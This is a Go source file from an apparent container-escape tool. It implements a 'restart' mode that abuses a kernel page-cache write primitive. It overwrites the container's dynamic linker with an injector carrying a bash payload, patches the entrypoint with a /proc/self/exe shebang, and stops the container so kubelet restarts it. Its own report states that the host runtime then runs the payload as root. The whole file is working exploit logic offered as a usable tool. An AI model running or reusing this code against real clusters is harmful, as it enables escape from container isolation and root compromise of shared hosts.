// Package restartmode implements the restart escape strategy: overwrite the
// container's dynamic linker with the injector, patch the entrypoint with the
// /proc/self/exe shebang, and stop the container so kubelet restarts it.
package restartmode

import (
	"context"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"strconv"
	"syscall"
	"time"

	"page-cache-container-escape/internal/core"
	"page-cache-container-escape/internal/engine"
	"page-cache-container-escape/internal/injector"
	"page-cache-container-escape/internal/modes/execmode"
	"page-cache-container-escape/internal/payload"
	"page-cache-container-escape/internal/targets"
	pccev1alpha1 "page-cache-container-escape/pkg/apis/pcce/v1alpha1"
)

type Mode struct{}

func New() *Mode { return &Mode{} }

func (m *Mode) Name() string { return "restart" }

func (m *Mode) Summary() string {
	return "Patch the dynamic linker and entrypoint, then stop the container"
}

func (m *Mode) Execute(ctx context.Context, req core.EscapeRequest, primitives *core.PrimitiveRegistry) (*pccev1alpha1.EscapeReport, error) {
	// If the container has no usable linker and a runtime-created placeholder
	// would not survive a container restart, route through loader-assisted exec
	// instead of attempting a restart chain that would lose the placeholder.
	linkerReports := targets.InspectLinkerCandidates(injector.MaxBinarySize())
	if _, usable := targets.FindUsableLinker(linkerReports); !usable {
		placeholderPersistent := false
		if placeholder, ok := targets.FindPlaceholderCandidate(linkerReports); ok {
			placeholderPersistent, _, _ = targets.PlaceholderPathPersistent(placeholder.Path)
		}
		if !placeholderPersistent {
			// Route through exec mode without restarting the container. Exec mode
			// automatically selects loader-assisted exec when a writable
			// placeholder can be created, otherwise falls back to direct capture.
			execReq := req
			execReq.Mode = "exec"
			execReq.ViaLinker = false
			execReq.Target = "/bin/sh"
			execReq.RestartTarget = ""
			report, err := execmode.New().Execute(ctx, execReq, primitives)
			if report != nil {
				report.Status.Warnings = append([]string{
					"dynamic linker placeholder would not survive a container restart; routed through exec mode without restarting the container",
				}, report.Status.Warnings...)
			}
			return report, err
		}
	}

	primitiveReq := req.Primitive
	if primitiveReq == "" {
		primitiveReq = "auto"
	}
	pid := req.PID
	if pid <= 0 {
		pid = 1
	}

	report := &pccev1alpha1.EscapeReport{
		TypeMeta: pccev1alpha1.NewTypeMeta(pccev1alpha1.KindEscapeReport),
		Spec: pccev1alpha1.EscapeSpec{
			Command:   "escape",
			Mode:      "restart",
			Primitive: primitiveReq,
			Payload:   req.Command,
			Restore:   payload.RestoreLabel(req.AutoRestore),
			PID:       pid,
			DryRun:    req.DryRun,
		},
	}
	steps := []pccev1alpha1.Step{
		{Index: 1, Total: 3, Title: "Patch dynamic linker"},
		{Index: 2, Total: 3, Title: "Patch entrypoint"},
		{Index: 3, Total: 3, Title: "Schedule container stop"},
	}
	report.Status.Steps = steps

	sel, selErr := engine.SelectPrimitive(ctx, primitives, primitiveReq)
	report.Spec.Probes = engine.ProbeEntries(sel.Probes)
	if sel.Selected == nil {
		cause := "no page-cache write primitive is available"
		hint := "ensure the tls module is loaded on the host, or use a kernel affected by Copy Fail"
		var ee *core.ExitError
		if errors.As(selErr, &ee) {
			if ee.Message != "" {
				cause = ee.Message
			}
			if ee.Hint != "" {
				hint = ee.Hint
			}
		}
		markAllSkipped(report.Status.Steps)
		report.Status.State = "failed"
		report.Status.Cause = cause
		report.Status.Hint = hint
		if selErr == nil {
			selErr = &core.ExitError{Code: core.ExitPrimitive, Message: cause, Hint: hint}
		}
		return report, selErr
	}
	report.Spec.PrimitiveSelected = sel.Selected.Name()

	bashPayload := payload.Bash(payload.Command(req.Command, req.AutoRestore))
	patchedInjector, patchErr := injector.PatchForPrimitive(sel.Selected.Name(), bashPayload)
	if patchErr != nil {
		markAllSkipped(report.Status.Steps)
		cause := "injector payload preparation failed"
		hint := fmt.Sprintf("verify the injector artifact for %s", injector.Platform())
		report.Status.State = "failed"
		report.Status.Cause = cause
		report.Status.Hint = hint
		report.Status.Diagnostics = []string{patchErr.Error()}
		return report, &core.ExitError{Code: core.ExitEnvironment, Message: cause, Hint: hint, Err: patchErr}
	}

	entrypoint, warnings, resolveErr := targets.ResolveEntrypoint(pid)
	if req.RestartTarget != "" {
		warnings = append(warnings, fmt.Sprintf("restart target override: %s (pid %d actual exe: %s)", req.RestartTarget, pid, entrypoint))
		entrypoint = req.RestartTarget
	}
	if resolveErr != nil && req.RestartTarget == "" {
		markAllSkipped(report.Status.Steps)
		cause := "could not resolve container entrypoint"
		hint := fmt.Sprintf("check that pid %d exists or pass --restart-target", pid)
		report.Status.State = "failed"
		report.Status.Cause = cause
		report.Status.Hint = hint
		report.Status.Diagnostics = []string{resolveErr.Error()}
		return report, &core.ExitError{Code: core.ExitFailure, Message: cause, Hint: hint, Err: resolveErr}
	}
	report.Spec.Entrypoint = entrypoint
	if err := targets.ValidateShebangTarget(entrypoint, len(payload.SelfShebang)); err != nil {
		markAllSkipped(report.Status.Steps)
		cause := "entrypoint cannot hold the shebang patch"
		hint := "use exec mode or pass a suitable --restart-target"
		report.Status.State = "failed"
		report.Status.Cause = cause
		report.Status.Hint = hint
		report.Status.Diagnostics = []string{err.Error()}
		return report, &core.ExitError{Code: core.ExitFailure, Message: cause, Hint: hint, Err: err}
	}
	report.Status.Warnings = append([]string(nil), warnings...)

	if req.DryRun {
		linkerReports := targets.InspectLinkerCandidates(len(patchedInjector))
		planned := "none"
		if r, ok := targets.FindUsableLinker(linkerReports); ok {
			planned = r.Path
		} else if r, ok := targets.FindPlaceholderCandidate(linkerReports); ok {
			planned = r.Path
		} else if len(targets.LinkerPaths) > 0 {
			planned = targets.LinkerPaths[0]
		}
		report.Spec.LinkerTarget = planned
		for i := range report.Status.Steps {
			report.Status.Steps[i].Status = "pending"
		}
		report.Status.State = "not executed"
		return report, nil
	}

	// Step 1: patch dynamic linker.
	start := time.Now()
	ensure, err := targets.EnsureLinker(len(patchedInjector))
	if err != nil {
		cause := "no usable dynamic linker target"
		hint := "create a placeholder linker path with write permission or use exec mode"
		report.Status.Steps[0].Status = "failed"
		report.Status.Steps[0].DurationMs = time.Since(start).Milliseconds()
		markAllSkippedFrom(report.Status.Steps, 2)
		report.Status.State = "failed"
		report.Status.FailedStep = 1
		report.Status.FailedTitle = report.Status.Steps[0].Title
		report.Status.Cause = cause
		report.Status.Hint = hint
		report.Status.Diagnostics = []string{err.Error()}
		return report, &core.ExitError{Code: core.ExitFailure, Message: cause, Hint: hint, Err: err}
	}
	report.Spec.LinkerTarget = ensure.Path
	if ensure.CreatedPlaceholder {
		warnings = append(warnings, fmt.Sprintf("created placeholder dynamic linker: %s", ensure.Path))
		report.Status.Warnings = append([]string(nil), warnings...)
	}
	preferDirect := ensure.CreatedPlaceholder
	if !preferDirect {
		if persistent, _, _ := targets.PlaceholderPathPersistent(ensure.Path); persistent {
			preferDirect = true
		}
	}
	writeMode, err := engine.WriteInjectorFile(ctx, sel.Selected, ensure.Path, patchedInjector, preferDirect)
	if err != nil {
		cause, hint := engine.ClassifyWriteError(err, "dynamic linker")
		report.Status.Steps[0].Status = "failed"
		report.Status.Steps[0].DurationMs = time.Since(start).Milliseconds()
		markAllSkippedFrom(report.Status.Steps, 2)
		report.Status.State = "failed"
		report.Status.FailedStep = 1
		report.Status.FailedTitle = report.Status.Steps[0].Title
		report.Status.Cause = cause
		report.Status.Hint = hint
		report.Status.Diagnostics = append(report.Status.Diagnostics, err.Error())
		return report, &core.ExitError{Code: core.ExitFailure, Message: cause, Hint: hint, Err: err}
	}
	report.Status.Steps[0].Status = "succeeded"
	dest := ensure.Path + " page cache"
	if writeMode == "direct" {
		dest = ensure.Path
	}
	if ensure.CreatedPlaceholder {
		report.Status.Steps[0].Summary = fmt.Sprintf("created placeholder and wrote injector (%d bytes) to %s", len(patchedInjector), dest)
	} else {
		report.Status.Steps[0].Summary = fmt.Sprintf("wrote injector (%d bytes) to %s", len(patchedInjector), dest)
	}
	report.Status.Steps[0].DurationMs = time.Since(start).Milliseconds()
	report.Status.Steps[0].Details = map[string]any{
		"path":               ensure.Path,
		"bytesWritten":       len(patchedInjector),
		"createdPlaceholder": ensure.CreatedPlaceholder,
		"writeMode":          writeMode,
		"primitive":          sel.Selected.Name(),
	}

	// Step 2: patch entrypoint.
	start = time.Now()
	if err := engine.WritePageCache(ctx, sel.Selected, entrypoint, 0, []byte(payload.SelfShebang)); err != nil {
		cause, hint := engine.ClassifyWriteError(err, "entrypoint")
		report.Status.Steps[1].Status = "failed"
		report.Status.Steps[1].DurationMs = time.Since(start).Milliseconds()
		report.Status.Steps[2].Status = "skipped"
		report.Status.State = "failed"
		report.Status.FailedStep = 2
		report.Status.FailedTitle = report.Status.Steps[1].Title
		report.Status.Cause = cause
		report.Status.Hint = hint
		report.Status.Diagnostics = append(report.Status.Diagnostics, err.Error())
		return report, &core.ExitError{Code: core.ExitFailure, Message: cause, Hint: hint, Err: err}
	}
	report.Status.Steps[1].Status = "succeeded"
	report.Status.Steps[1].Summary = fmt.Sprintf("wrote shebang to %s page cache", entrypoint)
	report.Status.Steps[1].DurationMs = time.Since(start).Milliseconds()
	report.Status.Steps[1].Details = map[string]any{
		"path":         entrypoint,
		"bytesWritten": len(payload.SelfShebang),
		"content":      payload.SelfShebang,
	}

	// Step 3: schedule container stop in a detached helper. The parent must
	// exit first so the report can be delivered before the container dies.
	start = time.Now()
	exe, exeErr := os.Executable()
	if exeErr != nil || exe == "" {
		exe = "/proc/self/exe"
	}
	helper := exec.Command(
		exe,
		"__crash",
		"--pid", strconv.Itoa(pid),
		"--parent-pid", strconv.Itoa(os.Getpid()),
		"--timeout", req.Timeout.String(),
		"--delay", "300ms",
	)
	helper.SysProcAttr = &syscall.SysProcAttr{Setsid: true}
	if err := helper.Start(); err != nil {
		cause := "could not schedule container stop"
		hint := "check process permissions or use exec mode"
		report.Status.Steps[2].Status = "failed"
		report.Status.Steps[2].DurationMs = time.Since(start).Milliseconds()
		report.Status.State = "failed"
		report.Status.FailedStep = 3
		report.Status.FailedTitle = report.Status.Steps[2].Title
		report.Status.Cause = cause
		report.Status.Hint = hint
		report.Status.Diagnostics = append(report.Status.Diagnostics, err.Error())
		return report, &core.ExitError{Code: core.ExitFailure, Message: cause, Hint: hint, Err: err}
	}
	_ = helper.Process.Release()
	report.Status.Steps[2].Status = "succeeded"
	report.Status.Steps[2].Summary = fmt.Sprintf("scheduled container stop for pid %d after this command exits", pid)
	report.Status.Steps[2].DurationMs = time.Since(start).Milliseconds()
	report.Status.Steps[2].Details = map[string]any{
		"pid":     pid,
		"trigger": "deferred",
	}

	report.Status.State = "triggered"
	report.Status.Next = []string{
		"A helper process stops the container after this command exits.",
		"Restart 1: container loads the injected linker and patches host runtime.",
		"Restart 2: host runtime executes the payload as root.",
	}
	if req.AutoRestore {
		report.Status.Restore = "automatic via drop_caches after the payload runs."
	} else {
		report.Status.Restore = "manual; run echo 3 > /proc/sys/vm/drop_caches on the host after verification."
	}
	return report, nil
}

func markAllSkipped(steps []pccev1alpha1.Step) {
	for i := range steps {
		steps[i].Status = "skipped"
	}
}

func markAllSkippedFrom(steps []pccev1alpha1.Step, fromIndex int) {
	for i := range steps {
		if steps[i].Index >= fromIndex {
			steps[i].Status = "skipped"
		}
	}
}
